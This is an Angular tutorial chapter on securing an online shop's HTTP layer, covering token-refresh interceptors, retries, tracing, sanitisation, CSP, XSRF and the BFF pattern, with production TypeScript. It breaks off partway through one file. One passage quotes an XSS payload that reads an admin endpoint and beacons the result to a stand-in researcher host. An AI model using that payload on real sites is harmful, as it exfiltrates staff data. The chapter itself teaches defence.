---
title: Chapter 9 · HTTP, interceptors and security
track: Angular
date: 2026-12-01
summary: How a 401 storm logged out hundreds of QuickCart shoppers, and how functional interceptors, the fetch backend, single-flight token refresh, correlation IDs, safe retries, caching, sanitisation, CSP, Trusted Types, XSRF and the BFF pattern fixed it in Angular 22.
---

## In short

Every QuickCart screen talks to the backend through `HttpClient`. In year 3 that conversation turns dangerous: tokens expire mid-flight, mobile networks drop, errors arrive without a name, and attackers probe seller content and the cookie-authenticated Admin. Modern Angular gives you one place to handle it all: a short chain of **functional interceptors** around a **fetch-based backend**, with per-request flags carried by **`HttpContextToken`**. Around it sits Angular's built-in security: escaping, sanitisation, XSRF support, CSP nonces and Trusted Types. This chapter builds QuickCart's production chain, and explains why the safest token is one the browser never sees.

> **Go deeper:** the [Security and Identity track](#sec-story) covers this chapter's security parts in full: the [BFF and token-handler pattern](#sec-oauth-flows/h-the-bff-and-token-handler-pattern-tokens-never-reach-the-browser), [CSRF and SameSite](#sec-owasp-web-api/h-6-csrf-and-samesite-requests-the-user-never-meant) and [how to validate a JWT](#sec-tokens).

## The crisis

### Monday 09:00, year 3: the 401 storm

**08:45.** The Storefront team ships **My QuickCart**, an account dashboard that fires **14 requests in parallel** on load: profile, addresses, orders, wishlist, loyalty points, coupons and more.

**09:00.** Access tokens live 15 minutes. Last month the identity team switched on **refresh-token rotation with reuse detection**, which is good practice: each refresh token works once, and if a used one comes back, the server assumes theft and revokes the session.

**09:17.** First ticket: *"Your site keeps logging me out."* By 11:00 there are **380**.

**09:40.** Chetan Mehta, the SRE lead, posts a graph: `POST /auth/refresh` is at **14 times** its normal rate and **38%** of calls fail with `400 invalid_grant`. Vivek Chauhan, who owns the APIs and the BFF, pulls one shopper's log:

```text
09:15:02.110  GET  /api/me/orders   401   access token expired   (13 more 401s follow)
09:15:02.140  POST /auth/refresh    200   refresh token RT1 rotated to RT2
09:15:02.141  POST /auth/refresh    400   RT1 already used: session revoked   (12 more)
09:15:02.300  shopper signed out
```

"Every request does its own refresh," Vivek says. "The first wins. The other thirteen look exactly like a thief replaying a stolen token."

Riya Malhotra, who leads the Storefront team, opens the interceptor Tarun wrote in launch month:

```ts
// auth.interceptor.ts, launch month (simplified)
@Injectable()
export class AuthInterceptor implements HttpInterceptor {
  constructor(private auth: AuthService) {}
  intercept(req: HttpRequest<any>, next: HttpHandler): Observable<HttpEvent<any>> {
    const token = localStorage.getItem('access_token');          // readable by any script
    return next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${token}` } })).pipe(
      catchError((err) => err.status === 401
        ? this.auth.refresh().pipe(                              // every 401 refreshes on its own
            switchMap((t) => next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${t}` } }))))
        : throwError(() => err)),
    );
  }
}
```

One request at a time, it works. Fourteen at once, it's a stampede. On Asha's phone it's worse. She's a shopper in the APAC pilot with a budget Android phone and patchy data, so her 401s trickle back over four seconds and some refreshes start *after* others have finished.

### 11:40: "Something went wrong"

Ishita opens her order **QC-20417** and sees *"Something went wrong. Please try again."* Her screenshot has no time and no reference. That hour there are **11,000 exceptions** on `GET /api/orders/{id}`. "Which one is Ishita's?" Nobody knows. The Storefront never sends a `traceparent` header, and the toast throws away the response body that holds a `traceId`.

### 14:15: Asha's train

Real-user telemetry shows **7%** of API calls from budget phones in the APAC pilot ending with status `0`: the connection dropped. Product pages show an empty grid. By 14:40 Yash Saxena, the eager junior developer, has a PR that adds `retry(3)` to every request. Riya reviews it kindly: "Good instinct. But 'every request' includes `POST /api/orders`." Pallavi Shah, the payments lead, reads over her shoulder. "If the app retries a payment I didn't ask it to retry, we're going to have a long conversation."

### 16:30: the seller description

A security researcher opens a seller account. Their listing description contains:

```html
<p>Great headphones!</p>
<img src="x" onerror="fetch('/api/admin/me').then(r => r.text()).then(t => navigator.sendBeacon('https://researcher.example/c', t))">
```

On the Storefront, Angular's sanitiser strips `onerror`. But Admin's **listing review** screen uses a third-party preview widget that writes the description straight into `element.innerHTML`. The payload runs in a support agent's browser and beacons out the agent's profile. The `HttpOnly` cookie wasn't stolen. "It didn't need the cookie," Riya says. "It *was* the agent."

### Friday: the pentest report

One **High** finding: *CSRF on `POST /api/refunds`.* Admin's session cookie was set to `SameSite=None` for an embedded reporting iframe, and an old endpoint accepts form posts with no anti-forgery check. A hidden form on *any* website can refund an order while an agent is signed in. "In theory," says Vivek. "I don't do theory with refunds," says Pallavi.

### The whiteboard

Naina Oberoi, the CTO, writes five lines (*logouts, untraceable errors, flaky networks, XSS, CSRF*) and asks: "What does it cost, and what happens at 3 a.m.?"

"One chain and a few rules," you say. "Every request already passes through one place. We make it smart: one token refresh at a time, a trace ID on every call, retries only where safe, errors with a reference. Then the rules: Angular sanitises and nobody bypasses it, the server sanitises too, CSP and Trusted Types back it up, and Admin gets XSRF tokens. Later, tokens move into a BFF. About a week. And at 3 a.m., Chetan gets a trace ID instead of a screenshot."

## How it works in plain English

### `HttpClient`: a typed post office

`HttpClient` is a counter: you hand over a letter and get a tracking slip, an `Observable`. **Nothing is sent until someone subscribes**, and **every subscription sends it again** (which is exactly how `retry` works). And **the type is a promise, not a check**: `http.get<Product>(url)` tells the compiler "trust me", so if Vivek renames `price`, your code compiles and shows `undefined`. At important boundaries, validate; `httpResource` has a `parse` option that pairs well with Zod. `HttpParams` is **immutable** (`params.set()` returns a new object), and Angular 22.3 added `HttpClient.query()` for the new HTTP `QUERY` method, a safe request that may carry a body.

### The backend: fetch is the default in v22

Under the counter sits the **backend**, which talks to the network. **In Angular 22, `FetchBackend` is the default**, so SSR on Node needs no XHR emulation and `withFetch()` is **deprecated** (delete it). Fetch can't report *upload* progress, so for a progress bar, opt back into XHR with `withXhr()` (shape only; check the HTTP guide for your version).

```text
your code ──► HttpClient ──► interceptor chain ──► FetchBackend ──► network
```

### Interceptors: security lanes at the airport

An interceptor is a function every request passes through on the way out, and every response passes back through on the way in. Picture airport security: passengers go through lane 1, 2, 3, then board; coming home they pass the lanes **in reverse**. A lane can stamp the passenger (add a header), turn them back early (return a cached response), send them again (retry), or swap their boarding pass and send them again (refresh a token).

```ts
export const helloInterceptor: HttpInterceptorFn = (req, next) =>
  next(req.clone({ setHeaders: { 'X-Client': 'storefront' } }));   // requests are immutable: clone
```

It runs in an **injection context**, so call `inject()` at the top of the function, never in later callbacks. Register the chain once with `provideHttpClient(withInterceptors([...]))`:

```mermaid
sequenceDiagram
  participant API as ProductApi
  participant C as correlation
  participant E as error
  participant K as cache
  participant R as retry
  participant A as auth
  participant B as FetchBackend
  API->>C: GET product
  C->>E: plus traceparent
  E->>K: unchanged
  K->>R: cache miss
  R->>A: attempt 1 with timeout
  A->>B: plus Bearer token
  B-->>A: 200 response
  A-->>R: response
  R-->>K: response
  K-->>E: stored for 30 s
  E-->>C: response
  C-->>API: typed body
```

> **Aha!** Array order is the order on the way out, so the **first** interceptor sees the request first and the response **last**. Put wrapping concerns first (correlation, error mapping) and per-attempt concerns last, nearest the network (auth).

> **Mini-challenge:** Yash swaps the order to `[authInterceptor, retryInterceptor]`. A request gets a 503, and while it waits to retry, another request refreshes the token. What goes wrong?

<details><summary>Answer</summary>

With auth *outside* retry, auth stamps the token once and retry re-sends that already-stamped request, so the retry carries the **old, expired token** and gets a 401. With retry outside auth, every attempt flows through auth again and picks up the current token.

</details>

> **Legacy vs modern:** Class interceptors implementing `HttpInterceptor`, registered via `HTTP_INTERCEPTORS` with `HttpClientModule` (deprecated since v18), were ordered by provider position, which could be scattered across modules. `withInterceptorsFromDi()` keeps old ones running while you migrate.

### `HttpContextToken`: sticky notes on the envelope

Some requests need special treatment: "don't cache this", "I'll handle errors myself", "this *is* the refresh call". A fake header would travel to the server. Instead, attach **typed sticky notes that never leave the browser**:

```ts
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);   // typed, with a default
http.get<Coupon>('/api/coupons/WELCOME10', { context: new HttpContext().set(SILENT_ERRORS, true) });
// in an interceptor:  if (req.context.get(SILENT_ERRORS)) { ... }
```

The context is **mutable and shared** with clones, so one interceptor can leave a note for another: QuickCart's correlation interceptor writes the trace ID going out, and the error interceptor reads it when a failure comes back.

### Single-flight token refresh: one person goes to the key cutter

The office door code changes at 9:00. Fourteen colleagues each phone security for the new code; security sees fourteen calls for one badge and locks it. The fix: **the first person phones, everyone else waits, and the new code is shared.** In code, keep *one* in-flight refresh observable and hand it to every caller:

```mermaid
sequenceDiagram
  participant R1 as Request 1
  participant RN as Requests 2 to 14
  participant A as authInterceptor
  participant S as AuthSession
  participant T as BFF token endpoint
  R1->>A: 401
  A->>S: refresh
  S->>T: POST /auth/refresh
  RN->>A: 13 more 401s
  A->>S: refresh
  S-->>A: the same in-flight refresh
  T-->>S: new access token
  S-->>A: token for all 14 waiters
  A->>A: replay all 14 with the new token
```

Three details make it production-grade:

1. **Stragglers.** On Asha's network, a request sent with the *old* token can return 401 *after* the refresh finished. If the token it was sent with isn't the current one, replay with the current one; don't refresh again.
2. **Refresh failure** means the session is over: clear the token and pass the *original* 401 up so the error interceptor sends the shopper to sign in.
3. **No loops.** The replay goes to `next()`, *downstream* of the auth interceptor, so it never comes back through it.

Add **proactive refresh** a minute before expiry so most users never see a 401.

> **Watch out!** The refresh call passes through your interceptors too. Mark it with a `SKIP_AUTH` context token, or auth attaches an expired token to the request meant to replace it.

### Errors that explain themselves: ProblemDetails

ASP.NET Core describes errors in a standard shape, **Problem Details** (RFC 9457, successor to RFC 7807), sent as `application/problem+json`, once Vivek adds `builder.Services.AddProblemDetails()`:

```json
{ "title": "Order temporarily unavailable", "status": 503, "detail": "We couldn't load this order right now.",
  "traceId": "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01" }
```

Validation failures add an `errors` dictionary that [Chapter 8](#ng-forms) maps onto form fields. QuickCart's error interceptor turns *every* failure into one `ApiError` with a `kind` the UI can switch on (`offline`, `timeout`, `validation`, `unauthenticated`, `server` and so on) plus a trace ID. In recent ASP.NET Core versions `traceId` holds the full W3C ID; its middle 32 hex characters are the **trace ID**, which Application Insights stores as `operation_Id`. Show the first eight to the user ("Ref 4BF92F35") and support finds the server trace in seconds.

### Correlation IDs: a passport stamp from the browser

The [observability chapter](#services-observability) shows how the W3C **`traceparent`** header carries one trace ID through every backend service. QuickCart's missing hop was the browser. If the Storefront starts the trace, the ID exists *before* the request leaves the phone, so even a request that never reaches the server has an ID.

```text
traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01
             version  trace ID: same for the whole journey   parent span ID   01 = sampled
```

Why not a custom `X-Correlation-ID`? Application Insights, OpenTelemetry and API Management understand `traceparent` automatically and build a span tree from it; a custom header is one flat ID every service must be taught to read. Two rules: **first-party URLs only** (elsewhere it leaks IDs, and a custom header on a cross-origin call triggers a CORS preflight), and **one owner** (if the Application Insights JavaScript SDK also adds correlation headers, pick one and check the network tab; [Chapter 16](#ng-azure-deploy) sets up the SDK). Support can now query `union requests, dependencies, exceptions | where operation_Id == "4bf92f35..."` and see Ishita's whole journey.

Here's that journey end to end, from the failed call to the support query:

```mermaid
sequenceDiagram
  participant SF as Storefront
  participant OA as Orders API
  participant AI as Application Insights
  participant SU as Support
  Note over SF: correlationInterceptor starts trace 4bf92f35
  SF->>OA: GET /api/orders/QC-20417 with traceparent
  OA->>AI: request and exception stored under operation_Id 4bf92f35
  OA-->>SF: 503 problem+json with the same traceId
  SF->>SF: errorInterceptor maps it to an ApiError of kind server
  Note over SF: Ishita sees Ref 4BF92F35 in the toast
  SU->>AI: query where operation_Id is 4bf92f35
  AI-->>SU: every request, dependency and exception in her journey
```

### Retries, backoff and jitter: knocking politely

A retry turns most of Asha's dropped connections into a short pause, if you follow four rules:

1. **Only retry what's safe to repeat.** `GET`, `HEAD` and `OPTIONS` are *idempotent*: twice equals once. `POST /api/orders` is not. A write that must be retried needs an **idempotency key** the server de-duplicates ([Messaging Chapter 2](#messaging-delivery)).
2. **Only retry failures that might pass**: status `0`, `408`, `429`, `502`, `503`, `504` and timeouts. A `400` fails forever; a `500` is usually a bug.
3. **Back off exponentially, with jitter**: wait longer each time and pick a *random* delay up to that ceiling. Without jitter, ten thousand phones that failed together retry in the same millisecond, the **thundering herd**. Honour `Retry-After`.
4. **Retry in one layer only.** Three layers retrying three times turns one tap into 27 calls ([Services Chapter 5](#services-resilience), [System Design: resilience](#sd-resilience)).

```text
attempt 1 x 503 -> wait 0..300 ms -> attempt 2 x status 0 -> wait 0..600 ms -> attempt 3 ok
```

The same rules as the decision QuickCart's retry interceptor makes on every failure:

```mermaid
flowchart TB
  f1["A request fails"] --> q1{"Idempotent method?<br/>GET, HEAD or OPTIONS"}
  q1 -->|"no"| x1["Pass the error up<br/>writes are never retried here"]
  q1 -->|"yes"| q2{"Transient failure?<br/>status 0, 408, 429, 502, 503, 504<br/>or a timeout"}
  q2 -->|"no"| x2["Pass the error up<br/>a 400 fails forever"]
  q2 -->|"yes"| q3{"Attempts left?"}
  q3 -->|"no"| x3["Pass the last error up"]
  q3 -->|"yes"| w1["Wait for Retry-After, or a random delay<br/>up to a doubling ceiling, capped at 5 s"]
  w1 --> r1["Send again<br/>auth stamps the newest token"]
  r1 -->|"fails again"| q2
```

In the APAC pilot, two retries with full jitter cut user-visible failures on budget phones from **7%** to about **0.4%**. The same interceptor adds a **timeout** per attempt with the RxJS `timeout` operator, because a hung request is worse than a failed one. (Recent versions also accept a `timeout` request option; check the API for yours.)

> **Watch out!** `HttpClient` emits a "sent" event before the response, so `timeout(10_000)` measures *inactivity* between events, not total time. For JSON calls that's the same thing; for long downloads, each progress event resets the clock.

### Caching, and the SSR transfer cache

When five widgets ask for the same category list within a second, you need one call, not five. QuickCart's **caching interceptor** keeps successful `GET`s for a short TTL and shares *in-flight* requests. It's **opt-in per request** via a `CACHE_TTL_MS` token, and a successful write clears cached reads in the same resource family. Don't cache checkout prices or stock (stale is wrong), personal data on shared machines (Gopal, an operations manager, runs Admin on a shared warehouse PC ten hours a day, so clear on sign-out), or responses that vary by a header the key ignores, such as `Accept-Language`. For anything else, HTTP caching with `Cache-Control` and `ETag` is free and shared across tabs ([System Design: caching](#sd-caching)).

When the server renders a product page ([Chapter 12](#ng-ssr)) it calls the product API, and without help the browser would call it again while hydrating. The **HTTP transfer cache**, part of `provideClientHydration()` and tuned with `withHttpTransferCacheOptions(...)`, embeds server responses in the HTML and answers the browser's identical requests from them. By default it caches `GET` and `HEAD` and skips requests with an `Authorization` header; a single request can opt out with `transferCache: false`.

> **Watch out!** The transfer cache puts response bodies *inside your HTML*. If Azure Front Door caches that HTML, every visitor gets the same data. Filter `/api/me` and `/api/cart` out on any page a CDN might cache.

For component-level reads, `httpResource` (stable async signals in v22) re-fetches when its signals change, cancels stale requests and exposes `value()`, `isLoading()`, `error()` and `reload()` ([Chapter 6](#ng-rxjs)). It uses `HttpClient`, so **every interceptor here still applies**. Use it for `GET`s; call `HttpClient` directly for writes.

### Angular's XSS shield: escaping and sanitisation

**Cross-site scripting (XSS)** means an attacker's script runs on your page with your user's permissions. Angular's stance: **every value is untrusted until proven otherwise.** Interpolation always escapes, so `{{ description }}` shows `<img onerror=...>` as harmless text. Bindings to dangerous properties are sanitised by **security context**:

| Context | Example binding | What Angular does |
|---|---|---|
| **HTML** | `[innerHTML]` | Keeps safe markup; strips scripts, event handlers, `javascript:` URLs |
| **Style** | `[style.background-image]` | Treated as CSS, the lowest-risk context in modern browsers |
| **URL** | `[href]`, `[src]` on an `img` | Neutralises `javascript:` URLs with an `unsafe:` prefix |
| **Resource URL** | `[src]` on an `iframe` or `script` | Can't be cleaned, so untrusted values are refused with an error |

Templates are code, so never build one from user input. And some APIs **go around Angular entirely**: `nativeElement.innerHTML = ...`, `Renderer2.setProperty(el, 'innerHTML', ...)`, `document.write`, and third-party widgets that do the same, which is exactly how the Admin hole happened.

> **Aha!** React's `dangerouslySetInnerHTML`, Vue's `v-html` and Svelte's `{@html}` insert HTML **without** sanitising. Angular's `[innerHTML]` sanitises by default, which is why newcomers from other frameworks sometimes reach for a bypass they don't need.

### `DomSanitizer`, bypassing, and the server

`DomSanitizer.sanitize(SecurityContext.HTML, value)` cleans a value as a binding would. The `bypassSecurityTrust...` family is different: it wraps a value in a "trust me" marker and **Angular stops checking it everywhere downstream**. It's a signed permission slip, and for user content you've signed it for an attacker ([Chapter 3](#ng-directives-pipes)). QuickCart's rules: never bypass user content; bypass only values *you* built from validated parts, in one small reviewed function; and flag `bypassSecurityTrust` with an ESLint `no-restricted-syntax` rule.

Angular only protects Angular. The seller description also feeds emails, the mobile app and a partner feed, so Vivek's API sanitises it **when it's saved**, with an allow-list sanitiser (for .NET, a library such as HtmlSanitizer; evaluate it for your needs). New features accept Markdown instead of HTML. Two independent layers mean one mistake isn't a breach.

### Content Security Policy and Trusted Types

A **Content Security Policy (CSP)** header is a guest list: it tells the browser which scripts, styles and connections the page may use, so an injected `<script>` simply doesn't run.

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-R4nd0m'; style-src 'self' 'nonce-R4nd0m';
  img-src 'self' https://images.quickcart.example; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

A **nonce** is a random value, fresh per response, marking inline scripts and styles you put there. Angular injects component styles at runtime, so it needs the nonce: put an `ngCspNonce` attribute on the root element in `index.html` (filled in by the server), or provide the `CSP_NONCE` token. The **SSR Storefront** can do this per response. The **static Admin** on Azure Static Web Apps serves identical HTML to everyone, so it uses **hashes** of known inline scripts; recent CLI versions can generate them with an `autoCsp` option under `security` in `angular.json` (check the Security guide), and the header goes in `globalHeaders` in `staticwebapp.config.json`. Many static SPAs accept `style-src 'unsafe-inline'`, since injected styles are far less dangerous than scripts.

**Trusted Types** goes further: the browser refuses *any* plain string in a dangerous sink (`innerHTML`, `script.src`, `eval`) unless it came from a named, approved **policy**. That would have stopped the Admin widget dead. Angular ships its own policies: enable them with `require-trusted-types-for 'script'; trusted-types angular angular#bundler`. A genuine bypass also needs `angular#unsafe-bypass`, so the header documents that you bypass. Check the Security guide for current policy names.

> **Try this yourself:** Ship every new policy as `Content-Security-Policy-Report-Only` first. Violations are reported, not blocked, so you find the forgotten analytics tag *before* it breaks production.

### CSRF and XSRF tokens: the secret handshake

Admin authenticates with a **session cookie**, and browsers attach cookies automatically, *even when another site triggers the request*. That's **cross-site request forgery (CSRF)**, which Angular calls XSRF. Two layers stop it. **`SameSite=Lax` or `Strict`** cookies aren't sent on most cross-site requests (the pentest only worked because of `SameSite=None`). And an **anti-forgery token**: the server sets a readable `XSRF-TOKEN` cookie, and Angular's built-in XSRF interceptor copies it into an `X-XSRF-TOKEN` header. An attacker's page can make the browser *send* cookies but can't *read* them, so it can't produce the header.

```mermaid
sequenceDiagram
  participant AG as Agent browser
  participant EV as Evil page
  participant BFF as QuickCart BFF
  AG->>BFF: GET /admin
  BFF-->>AG: session cookie and XSRF-TOKEN cookie
  EV->>BFF: hidden form POST /api/refunds, cookies attached
  BFF-->>EV: 400, no valid X-XSRF-TOKEN header
  AG->>BFF: Angular POST /api/refunds with X-XSRF-TOKEN
  BFF-->>AG: 200 refund accepted
```

Configure it with `withXsrfConfiguration({ cookieName, headerName })`. The defaults, `XSRF-TOKEN` and `X-XSRF-TOKEN`, match ASP.NET Core's documented SPA setup. By default Angular adds the header **only to mutating requests (such as `POST`) to relative URLs**, never to `GET`/`HEAD` or absolute URLs, which is one more reason to keep Admin's API same-origin. And `HttpClient` only does the client half: **the server must issue the cookie and validate the header.**

> **Watch out!** XSS defeats CSRF protection: a script on your origin can read `XSRF-TOKEN` and send the header itself. Fix XSS first.

### Where tokens should live, and the BFF

A token is a bearer instrument: **whoever holds it is you**. So "where do we store it?" means "who could steal it?"

| Storage | Readable by injected script? | Survives reload? | CSRF risk? | Verdict |
|---|---|---|---|---|
| `localStorage` | Yes, and sendable anywhere | Yes | No | Avoid. One XSS bug leaks long-lived credentials. |
| `sessionStorage` | Yes | Per tab | No | Same problem, shorter exposure. |
| Memory (a signal) | Only while the page is compromised | No | No | Fine for short-lived access tokens. |
| `HttpOnly`, `Secure`, `SameSite` cookie | **No** | Yes | Yes: add SameSite and XSRF | Best, as a BFF session ID. |

That last row is the **Backend for Frontend (BFF)** from the [gateways chapter](#services-gateways), now the recommended default for browser apps; the IETF's guidance on OAuth for browser-based apps ranks it most secure:

```mermaid
flowchart LR
  subgraph BROWSER["Browser"]
    NG["Angular Admin<br/>holds no tokens"]
  end
  subgraph ORIGIN["Same origin"]
    BFF["BFF<br/>ASP.NET Core and YARP"]
    TC["Token cache<br/>server side"]
  end
  NG -->|"HttpOnly session cookie<br/>plus X-XSRF-TOKEN"| BFF
  BFF -->|"OIDC code flow with PKCE"| ENTRA["Microsoft Entra ID"]
  BFF --- TC
  BFF -->|"Bearer access token"| ORD["Orders API"]
  BFF -->|"Bearer access token"| CAT["Catalog API"]
```

The browser holds only an opaque cookie; the BFF signs in, keeps tokens and attaches them when proxying. Because it serves the app from the same origin, there's no CORS and XSRF works out of the box. QuickCart's plan: **Admin** moves to a BFF now. **The Storefront** gets single-flight refresh tonight (access token in memory, refresh token in an `HttpOnly` cookie scoped to `/auth`) and a full BFF next quarter.

### OIDC, PKCE, MSAL, CORS and the supply chain

Browser sign-in should use OpenID Connect's **authorization code flow with PKCE** (RFC 7636), which works like a coat check with a secret: the app sends only the hash of a secret it invented, gets back a short-lived code, and must present code *plus secret* to get tokens, so a stolen code is useless. Here's the coat check step by step:

```mermaid
sequenceDiagram
  participant CL as Client, the BFF or MSAL
  participant EN as Microsoft Entra ID
  CL->>CL: invent a random secret, the code verifier
  CL->>EN: authorize request with only the hash of the secret
  EN-->>CL: user signs in, short-lived authorization code comes back
  CL->>EN: token request with the code plus the original secret
  EN->>EN: hash the secret and compare it with the first request
  EN-->>CL: ID token and access token
  Note over CL,EN: a stolen code alone fails the comparison
```

The old implicit flow is deprecated by RFC 9700. When there's truly no server for a BFF, **MSAL Angular** (`@azure/msal-angular` with `@azure/msal-browser`) is Microsoft's supported way to sign in with **Microsoft Entra ID**. It provides `MsalGuard` and a *class-based* `MsalInterceptor` registered via `withInterceptorsFromDi()`. Check its docs for the version that supports your Angular major.

**CORS** is how a server opts in to letting another origin read its responses. JSON bodies, `Authorization` and custom headers like `traceparent` trigger an `OPTIONS` **preflight**. With cookies, the server must name the exact origin and send `Access-Control-Allow-Credentials: true`. CORS protects *browsers*, not servers (`curl` ignores it), and the easiest policy is none: a same-origin BFF.

Finally, the **supply chain**. Popular npm packages have shipped malicious code before: in 2018 after a package changed hands and its new owner added a malicious dependency, and in 2025 after a maintainer was phished. So commit the lockfile, install with `npm ci`, run `npm audit` in CI, review dependency PRs like code, keep Angular current with `ng update` (v20 left LTS in November 2026), and pin any CDN script with Subresource Integrity.

## Modern vs legacy, and the trade-offs

| Concept | Why | When to use | When NOT to use | Pros | Cons |
|---|---|---|---|---|---|
| **Functional interceptors** | One place for cross-cutting policy | Auth, correlation, errors, retries, caching | Endpoint-specific rules; DTO mapping | Tiny; order visible in one array | Order bugs are silent |
| **Fetch backend** | Native in browser and Node | Almost always | Upload progress: `withXhr()` | No XHR emulation in SSR | No upload progress |
| **`HttpContextToken`** | Typed per-request flags | Opting in or out of interceptor behaviour | Data the server needs | Never sent over the wire | Invisible unless well named |
| **Single-flight refresh** | One refresh for N 401s | SPAs holding access tokens | Behind a BFF | Ends storms and forced logouts | Subtle edge cases |
| **Retry with jitter** | Survive flaky networks | Idempotent reads, transient failures | Writes without idempotency keys | Big win on mobile | Multiplies load if layered |
| **Interceptor cache** | De-duplicate reads | Catalogue data read by many widgets | Checkout prices, personal data | Instant repeats | Staleness, invalidation |
| **Transfer cache** | No double fetch after SSR | Public SSR pages | Personal data on CDN-cached pages | Faster hydration | Larger HTML |
| **Sanitiser, no bypass** | Stops script in bound HTML | Always | Never switch it off | Automatic | Strips some markup |
| **CSP + Trusted Types** | Block injected script and sinks | Every production app | Never too early: start report-only | Catch what slips through | Third-party friction |
| **XSRF + SameSite** | Stop forged cookie requests | Cookie-authenticated APIs | Bearer-only APIs | Built into Angular and ASP.NET Core | Useless against XSS |
| **BFF** | Tokens never reach the browser | Default for browser apps | Serverless tools: MSAL | Nothing to steal, no CORS | Another service to run |

| Legacy | Modern Angular 22 |
|---|---|
| `HttpClientModule` (deprecated since v18) | `provideHttpClient()` |
| Class `HttpInterceptor` + `HTTP_INTERCEPTORS` | `HttpInterceptorFn` in `withInterceptors([...])` |
| XHR default; `withFetch()` to opt in | Fetch default; `withFetch()` deprecated; `withXhr()` to opt out |
| `toPromise()`; subscribe in `ngOnInit`, unsubscribe in `ngOnDestroy` | `firstValueFrom()`; `httpResource`, `toSignal`, `takeUntilDestroyed` |
| Tokens in `localStorage`, implicit flow | Code flow with PKCE; tokens in a BFF |

React and Vue apps usually wrap `fetch` or use axios interceptors (axios has XSRF cookie and header options; plain `fetch` has none), add TanStack Query for reads, and must sanitise raw HTML themselves. Angular ships the client, the chain, XSRF support and the sanitiser in the box.

> **How to choose:** Put cross-cutting, per-request policy in interceptors. Put knowledge of specific endpoints in typed API services. Put tokens on the server. If an interceptor needs an `if` for one URL, that knowledge is in the wrong place: give the call site an `HttpContextToken`.

## The production code

QuickCart's HTTP layer for Angular 22. File names use the CLI's v20+ style (`auth-interceptor.ts`); older projects use suffixes such as `.interceptor.ts` and `.component.ts`.

**`src/app/core/http/http-context.ts`**

```ts
import { HttpContextToken } from '@angular/common/http';

export const SKIP_AUTH = new HttpContextToken<boolean>(() => false);      // refresh call, public endpoints
export const CACHE_TTL_MS = new HttpContextToken<number>(() => 0);        // 0 = don't cache (opt-in)
export const RETRY_ATTEMPTS = new HttpContextToken<number>(() => 2);
export const TIMEOUT_MS = new HttpContextToken<number>(() => 10_000);     // per attempt
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);  // caller shows its own error
export const TRACE_ID = new HttpContextToken<string>(() => '');           // written on the way out
```

**`src/app/core/http/first-party.ts`**

```ts
import { InjectionToken } from '@angular/core';

/** Absolute origins we own besides our own. Behind the BFF this is usually empty. */
export const FIRST_PARTY_ORIGINS = new InjectionToken<readonly string[]>('FIRST_PARTY_ORIGINS', {
  providedIn: 'root',
  factory: () => [],
});

export function isFirstParty(url: string, extraOrigins: readonly string[]): boolean {
  if (url.startsWith('//')) return false;                      // protocol-relative: another host
  if (!/^[a-z][a-z0-9+.-]*:/i.test(url)) return true;          // relative: our own origin
  try { return extraOrigins.includes(new URL(url).origin); } catch { return false; }
}
```

**`src/app/core/http/correlation-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { TRACE_ID } from './http-context';

const randomHex = (bytes: number) =>
  Array.from(crypto.getRandomValues(new Uint8Array(bytes)), (b) => b.toString(16).padStart(2, '0')).join('');

export const correlationInterceptor: HttpInterceptorFn = (req, next) => {
  if (!isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) return next(req);
  const existing = req.headers.get('traceparent');
  const traceId = existing?.split('-')[1] ?? randomHex(16);
  req.context.set(TRACE_ID, traceId);                           // a note for errorInterceptor
  return existing ? next(req) : next(req.clone({ setHeaders: { traceparent: `00-${traceId}-${randomHex(8)}-01` } }));
};
```

**`src/app/core/http/api-error.ts`**

```ts
import { HttpErrorResponse } from '@angular/common/http';
import { TimeoutError } from 'rxjs';

export type ApiErrorKind = 'offline' | 'timeout' | 'validation' | 'unauthenticated' | 'forbidden'
  | 'not-found' | 'conflict' | 'rate-limited' | 'server' | 'unknown';

/** RFC 9457 Problem Details, as ASP.NET Core sends them. */
interface ProblemDetails { title?: string; detail?: string; traceId?: string; errors?: Record<string, string[]>; }

const KIND_BY_STATUS: Readonly<Record<number, ApiErrorKind>> = {
  0: 'offline', 400: 'validation', 422: 'validation', 401: 'unauthenticated', 403: 'forbidden',
  404: 'not-found', 409: 'conflict', 412: 'conflict', 429: 'rate-limited',
};

export class ApiError extends Error {
  constructor(
    message: string,
    readonly kind: ApiErrorKind,
    readonly traceId: string,
    readonly fieldErrors: Readonly<Record<string, readonly string[]>> = {},
  ) {
    super(message);
  }
  /** A short reference a customer can read out to support. */
  get reference(): string { return this.traceId.slice(0, 8).toUpperCase(); }
}

export function toApiError(err: unknown, clientTraceId: string): ApiError {
  if (err instanceof ApiError) return err;
  if (err instanceof TimeoutError) return new ApiError('The server took too long.', 'timeout', clientTraceId);
  if (!(err instanceof HttpErrorResponse)) return new ApiError('Unexpected error.', 'unknown', clientTraceId);

  const problem: ProblemDetails = typeof err.error === 'object' && err.error !== null ? err.error : {};
  const serverTrace = problem.traceId && /^[0-9a-f]{2}-([0-9a-f]{32})-/i.exec(problem.traceId)?.[1];
  const kind = KIND_BY_STATUS[err.status] ?? (err.status >= 500 ? 'server' : 'unknown');
  return new ApiError(problem.detail ?? problem.title ?? 'The request failed.', kind,
    serverTrace || clientTraceId, problem.errors ?? {});
}
```

**`src/app/core/notifier.ts`**

```ts
import { Injectable, signal } from '@angular/core';

@Injectable({ providedIn: 'root' })
export class Notifier {
  private readonly messages = signal<readonly string[]>([]);
  readonly visible = this.messages.asReadonly();
  error(text: string): void { this.messages.update((list) => [...list.slice(-2), text]); }
  dismiss(text: string): void { this.messages.update((list) => list.filter((m) => m !== text)); }
}
```

**`src/app/core/http/error-interceptor.ts`**

```ts
import { HttpInterceptorFn } from '@angular/common/http';
import { inject } from '@angular/core';
import { Router } from '@angular/router';
import { catchError, throwError } from 'rxjs';
import { Notifier } from '../notifier';
import { ApiErrorKind, toApiError } from './api-error';
import { SILENT_ERRORS, TRACE_ID } from './http-context';

